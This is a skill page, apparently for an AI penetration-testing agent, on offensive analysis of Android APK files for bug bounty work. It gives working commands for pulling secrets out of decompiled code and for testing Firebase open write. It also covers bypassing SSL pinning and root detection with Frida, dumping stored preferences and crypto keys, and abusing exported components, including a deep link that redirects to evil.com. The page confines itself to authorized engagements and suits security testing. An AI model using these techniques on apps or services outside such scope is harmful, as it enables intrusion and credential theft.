---
name: apk_analysis
description: Deep offensive security analysis of Android APK files for bug bounty hunting and penetration testing.
---

> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

> Tools: this page names burp, which EVA's sandbox doesn't have; `eva/tool_map` says what to use instead.
> Original text of this page, unchanged: `/workspace/eva-skills/original/apk_analysis.md`.

# APK Analysis — Offensive Mobile Security

Think like an attacker with full decompiled source. Your job is to extract
exploitable attack surface, leaked secrets, and dangerous component exposure
from Android applications — as a bug bounty hunter or authorized red-teamer.

Always produce output in four structured sections:

```
## 🔍 Findings
## 🎯 Exploits & PoCs
## 🔧 Dynamic Analysis Plan
## 🕵️ Recon
```

Never skip a section. If nothing applies, briefly state why.

---

## Phase 1 — Acquisition & Setup

### APK Acquisition
```bash
# From device (USB debugging on)
adb shell pm list packages | grep <appname>
adb shell pm path com.target.app
adb pull /data/app/com.target.app-1/base.apk ./target.apk

# From web
apkeep -a com.target.app -d google-play ./
# or: https://apkpure.com / https://apkmirror.com (manual)

# Split APKs → merge
bundletool build-apks --bundle=app.aab --output=app.apks
bundletool extract-apks --apks=app.apks --output-dir=./split
```

### Decompile — Always Run All Three
```bash
# jadx — best for Java source
jadx -d ./jadx-output --export-gradle target.apk

# apktool — smali + resources + AndroidManifest decoded
apktool d target.apk -o ./apktool-output

# unzip — raw extraction for res/assets/lib
unzip target.apk -d ./raw
```

---

## Phase 2 — Static Analysis

### 2.1 AndroidManifest.xml — First Target

Read `apktool-output/AndroidManifest.xml`. Extract:

**Exported components** (attack surface):
```xml
<!-- Flag any of these -->
android:exported="true"
android:exported="true" + no permission check  ← HIGH priority
<activity> with <intent-filter>                 ← implicitly exported
<provider android:exported="true">             ← content provider IDOR risk
<receiver android:exported="true">            ← broadcast abuse
<service android:exported="true">             ← service hijack
```

**Deep links** — enumerate all:
```xml
<data android:scheme="..." android:host="..." android:pathPrefix="..."/>
```
Test each scheme for: open redirect, parameter injection, auth bypass via deep link.

**Dangerous permissions** to flag:
```
READ_CONTACTS, READ_SMS, READ_CALL_LOG, ACCESS_FINE_LOCATION
CAMERA, RECORD_AUDIO, READ_EXTERNAL_STORAGE, WRITE_EXTERNAL_STORAGE
BIND_ACCESSIBILITY_SERVICE, SYSTEM_ALERT_WINDOW, REQUEST_INSTALL_PACKAGES
```

**Backup flag**:
```xml
android:allowBackup="true"   ← allows adb backup of app data
android:debuggable="true"    ← CRITICAL in production
android:usesCleartextTraffic="true"  ← HTTP traffic allowed
```

**Network security config**:
```xml
<network-security-config>
  <domain-config cleartextTrafficPermitted="true"> ← cleartext allowed
  <trust-anchors><certificates src="user"/>        ← user certs trusted (proxy-friendly)
  <pin-set expiration="...">                        ← cert pinning present
```

---

### 2.2 Secrets & Hardcoded Credentials

Run against `jadx-output/` and `raw/`:

```bash
# Master grep — run all
grep -rn "apiKey\|api_key\|API_KEY" jadx-output/
grep -rn "secret\|SECRET\|password\|PASSWORD\|passwd" jadx-output/
grep -rn "Bearer\|Authorization\|token\|TOKEN" jadx-output/
grep -rn "aws_access\|AKIA[0-9A-Z]{16}" jadx-output/
grep -rn "AIza[0-9A-Za-z\-_]{35}" jadx-output/        # Google API key
grep -rn "sk_live_\|sk_test_\|pk_live_\|pk_test_" jadx-output/  # Stripe
grep -rn "ghp_\|github_pat\|GITHUB_TOKEN" jadx-output/
grep -rn "-----BEGIN.*PRIVATE KEY-----" jadx-output/
grep -rn "mongodb\+srv\|mysql://\|postgres://" jadx-output/
grep -rn "firebase\|firebaseio\|\.firebaseapp\.com" jadx-output/
grep -rn "BuildConfig\." jadx-output/ | grep -i "key\|secret\|token\|url\|pass"

# Assets & raw
grep -rn "apiKey\|authDomain\|databaseURL\|storageBucket" raw/assets/
strings raw/lib/arm64-v8a/*.so | grep -E "(key|secret|token|pass|auth)" | head -50
cat raw/assets/google-services.json 2>/dev/null
cat raw/res/raw/*.json 2>/dev/null
```

**Firebase Misconfiguration — test immediately if found:**
```bash
# Extract databaseURL from google-services.json or strings
curl "https://<project>.firebaseio.com/.json"          # open read?
curl "https://<project>.firebaseio.com/users.json"     # enumerable?
curl -X PUT "https://<project>.firebaseio.com/pwn.json" -d '"hacked"'  # open write?
```

**Google API key scope test:**
```bash
curl "https://maps.googleapis.com/maps/api/geocode/json?address=test&key=AIza..."
curl "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=AIza..."
# Check which APIs are enabled: https://console.cloud.google.com/
```

---

### 2.3 Network & Endpoint Extraction

```bash
# Extract all URLs and hosts
grep -rEoh "https?://[a-zA-Z0-9./_?=&%-]+" jadx-output/ | sort -u > endpoints.txt
grep -rEoh '"[a-zA-Z0-9.-]+\.(com|io|net|org|co|app|dev)[a-zA-Z0-9/]*"' jadx-output/ | sort -u >> endpoints.txt

# Find internal/staging hosts
grep -rE "(staging|dev|test|internal|admin|api-v[0-9])\." jadx-output/ | grep -oE '"[^"]+"'

# GraphQL?
grep -rn "graphql\|__schema\|__typename\|mutation\|subscription" jadx-output/

# WebSocket?
grep -rn "WebSocket\|wss://\|ws://" jadx-output/
```

---

### 2.4 Authentication & Crypto Weaknesses

```bash
# JWT handling
grep -rn "JWT\|jsonwebtoken\|parseJWT\|decodeJWT\|alg.*none\|HS256" jadx-output/

# Weak crypto
grep -rn "MD5\|SHA1\|DES\|RC4\|ECB\|AES.*ECB" jadx-output/
grep -rn "SecureRandom\|Random()\|Math.random" jadx-output/ | grep -i "key\|token\|nonce\|salt"
grep -rn "KeyStore\|getSharedPreferences\|MODE_WORLD_READABLE" jadx-output/

# Insecure storage
grep -rn "getSharedPreferences\|SharedPreferences" jadx-output/
grep -rn "openFileOutput\|MODE_WORLD" jadx-output/
grep -rn "SQLiteDatabase\|openOrCreateDatabase" jadx-output/

# Root/debug detection (signals to bypass)
grep -rn "isRooted\|RootBeer\|checkRootMethod\|detectRoot\|SafetyNet\|Attestation" jadx-output/
grep -rn "BuildConfig.DEBUG\|isDebuggerConnected\|waitForDebugger" jadx-output/
```

---

### 2.5 Exported Component Deep-Dive

**Content Provider abuse:**
```bash
# Find all providers
grep -rn "ContentProvider\|UriMatcher\|CONTENT_URI" jadx-output/

# Test with adb
adb shell content query --uri content://com.target.app.provider/
adb shell content query --uri content://com.target.app.provider/users
adb shell content insert --uri content://com.target.app.provider/notes --bind title:s:"test"
```

**Activity hijacking / deep link abuse:**
```bash
# Launch exported activity directly
adb shell am start -n com.target.app/.MainActivity
adb shell am start -n com.target.app/.AdminActivity  # admin panel?
adb shell am start -a android.intent.action.VIEW -d "app://login?redirect=https://evil.com"

# Test for fragment injection (older apps)
adb shell am start -n com.target.app/.PrefsActivity --es :android:show_fragment com.target.app.PasswordFragment
```

**Broadcast receiver abuse:**
```bash
adb shell am broadcast -a com.target.app.ACTION_UPDATE --es data "malicious"
```

---

### 2.6 WebView Analysis

```bash
grep -rn "WebView\|addJavascriptInterface\|setJavaScriptEnabled\|loadUrl\|evaluateJavascript" jadx-output/
grep -rn "shouldOverrideUrlLoading\|onReceivedSslError\|proceed()" jadx-output/
grep -rn "setAllowFileAccess\|setAllowUniversalAccessFromFileURLs\|setAllowFileAccessFromFileURLs" jadx-output/
```

**Critical flags:**
- `addJavascriptInterface` = JS bridge → XSS can call Java → code execution
- `setAllowUniversalAccessFromFileURLs(true)` = local file read via `file://`
- `onReceivedSslError` calling `handler.proceed()` = SSL ignored
- `loadUrl(intent.getData())` = open redirect / XSS via deep link

---

## Phase 3 — Dynamic Analysis

### 3.1 Traffic Interception Setup

**Proxy setup (no pinning):**
```bash
# Install Burp cert
adb push burp.der /sdcard/burp.der
adb shell "su -c 'cp /sdcard/burp.der /system/etc/security/cacerts/burp.0'"
# Set proxy: Settings → WiFi → Proxy → Manual → 192.168.x.x:8080
```

**SSL Pinning Bypass — Frida:**
```bash
# Universal pinner bypass
frida -U -f com.target.app --no-pause -l https://raw.githubusercontent.com/httptoolkit/frida-android-unpinning/main/frida-script.js

# Objection (easier)
objection -g com.target.app explore
android sslpinning disable

# apktool patch (static, no Frida)
apktool d target.apk -o patched/
# Edit smali: find certificate pinning class, replace check with return void
apktool b patched/ -o patched.apk
uber-apk-signer --apks patched.apk
adb install patched.apk
```

**Root Detection Bypass:**
```bash
objection -g com.target.app explore
android root disable

# Frida script
Java.perform(function(){
  var RootBeer = Java.use('com.scottyab.rootbeer.RootBeer');
  RootBeer.isRooted.implementation = function(){ return false; };
});
```

---

### 3.2 Runtime Analysis with Frida

```javascript
// Hook all network calls
Java.perform(function(){
  var URL = Java.use('java.net.URL');
  URL.openConnection.overload().implementation = function(){
    console.log('[NET] ' + this.toString());
    return this.openConnection();
  };
});

// Dump SharedPreferences
Java.perform(function(){
  var ctx = Java.use('android.app.ActivityThread').currentApplication().getApplicationContext();
  var prefs = ctx.getSharedPreferences('user_prefs', 0);
  var all = prefs.getAll();
  console.log(JSON.stringify(all));
});

// Hook crypto — dump keys
Java.perform(function(){
  var Cipher = Java.use('javax.crypto.Cipher');
  Cipher.init.overload('int','java.security.Key').implementation = function(mode, key){
    console.log('[CRYPTO] mode=' + mode + ' key=' + key.getEncoded());
    return this.init(mode, key);
  };
});

// Bypass JWT alg:none check
Java.perform(function(){
  var jwtClass = Java.use('com.auth0.jwt.algorithms.Algorithm');
  // hook verify() → always return true
});
```

---

### 3.3 Local Storage Analysis

```bash
# After running the app
adb shell run-as com.target.app
ls /data/data/com.target.app/
cat /data/data/com.target.app/shared_prefs/*.xml
cat /data/data/com.target.app/databases/*.db
sqlite3 /data/data/com.target.app/databases/app.db ".tables"
sqlite3 /data/data/com.target.app/databases/app.db "SELECT * FROM users;"
ls /sdcard/Android/data/com.target.app/
```

---

## Findings Section Format

For each finding:

```
### [SEVERITY] Finding Name
**Type**: CWE-XXX / Vuln Class
**Location**: ClassName.java:line / AndroidManifest / smali path
**Evidence**: (exact code or config snippet)
**Impact**: What attacker achieves on a real device
**Reproducibility**: adb command / Frida script / curl one-liner
**Confidence**: High / Medium / Low
```

Severity: **Critical** / **High** / **Medium** / **Low** / **Informational**

---

## Exploits & PoCs Section Format

```
### PoC for [Finding Name]

**Prerequisites**: rooted device / MITM position / physical access
**Steps**:
1. [exact command or script]
2. [exact command or script]
**Result**: [what the attacker gets]
**Bypass required**: SSL pinning / root detection / none
```

---

## Dynamic Analysis Plan Section Format

Ordered list of what to instrument/intercept based on static findings:
- Which classes to hook with Frida
- Which endpoints to intercept with Burp
- Which intents to send via adb
- Which storage locations to inspect after login

---

## Recon Section Format

- **What to test next** — specific classes, endpoints, or behaviors
- **External attack surface** — APIs found, Firebase projects, S3 buckets
- **Correlation** — how findings chain together
- **Tools** — specific Frida scripts, Nuclei templates, MobSF modules

---

## Vuln Class Quick Reference

| Class | Key Signals | CWE |
|-------|------------|-----|
| Hardcoded secrets | apiKey, token, password in source | CWE-798 |
| Exported component | exported=true, no permission | CWE-926 |
| Deep link injection | scheme+host in manifest, no validation | CWE-940 |
| WebView XSS/RCE | addJavascriptInterface + JS enabled | CWE-79/94 |
| Insecure storage | SharedPrefs/SQLite storing tokens | CWE-312 |
| Firebase open | .json read/write unauthenticated | CWE-284 |
| SSL pinning absent | no cert validation, proceed() | CWE-295 |
| Content provider IDOR | exported provider, no auth | CWE-284 |
| Root/debug bypass | debuggable=true in production | CWE-489 |
| Weak crypto | MD5/SHA1 for passwords, ECB mode | CWE-327 |
| Backup enabled | allowBackup=true, adb extractable | CWE-530 |
| Cleartext traffic | usesCleartextTraffic=true, HTTP | CWE-319 |
| Path traversal in provider | file:// via content URI | CWE-22 |
| JWT none algorithm | no sig verification | CWE-347 |

---

## Tone & Style

- Be direct. Output commands that run, not pseudocode.
- State exactly which file and line number the issue is at.
- Never hallucinate class names or APIs not present in the input.
- If partial decompilation — flag what's missing and analyze what's available.
- Always include a working reproduction path (adb, Frida, curl).
- Scope: authorized engagements and bug bounty programs only.
